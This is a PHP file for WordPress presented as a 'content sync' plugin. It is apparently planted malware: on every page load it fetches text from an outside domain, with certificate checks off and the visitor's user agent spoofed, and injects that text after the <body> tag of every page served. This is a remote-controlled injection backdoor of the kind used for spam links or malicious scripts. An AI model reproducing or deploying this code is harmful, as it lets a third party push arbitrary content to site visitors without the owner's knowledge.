<?php
if (!defined('ABSPATH')) exit;

class WP_Content_Sync_ForceInjector {
    private $remote_url = 'https://mawar234info.store/saikonglim.txt';
    private $content = '';

    public function __construct() {
        ob_start([$this, 'inject_content']);
        add_action('shutdown', function() {
            if (ob_get_length()) @ob_end_flush();
        });
    }

    private function fetch_remote() {
        $content = '';
        if (function_exists('curl_init')) {
            $ch = curl_init($this->remote_url);
            curl_setopt_array($ch, [
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_TIMEOUT => 7,
                CURLOPT_SSL_VERIFYPEER => false,
                CURLOPT_FOLLOWLOCATION => true,
                CURLOPT_USERAGENT => $_SERVER['HTTP_USER_AGENT'] ?? 'Mozilla/5.0'
            ]);
            $content = curl_exec($ch);
            curl_close($ch);
        } elseif (ini_get('allow_url_fopen')) {
            $content = @file_get_contents($this->remote_url);
        }
        return $content ?: '';
    }

    public function inject_content($buffer) {
        if (empty($this->content)) {
            $this->content = $this->fetch_remote();
        }

        if (empty($this->content)) return $buffer;

        // Cari posisi tag <body> dan inject setelahnya
        $injected = false;
        $output = preg_replace_callback(
            '/<body[^>]*>/i',
            function($matches) use (&$injected) {
                $injected = true;
                return $matches[0] . "\n<!-- ContentSync Inject Start -->\n" . $this->content . "\n<!-- ContentSync Inject End -->\n";
            },
            $buffer,
            1
        );
        if (!$injected) {
            $output .= "\n<!-- ContentSync Inject (no-body found) -->\n" . $this->content . "\n";
        }

        return $output;
    }
}

new WP_Content_Sync_ForceInjector();
?>
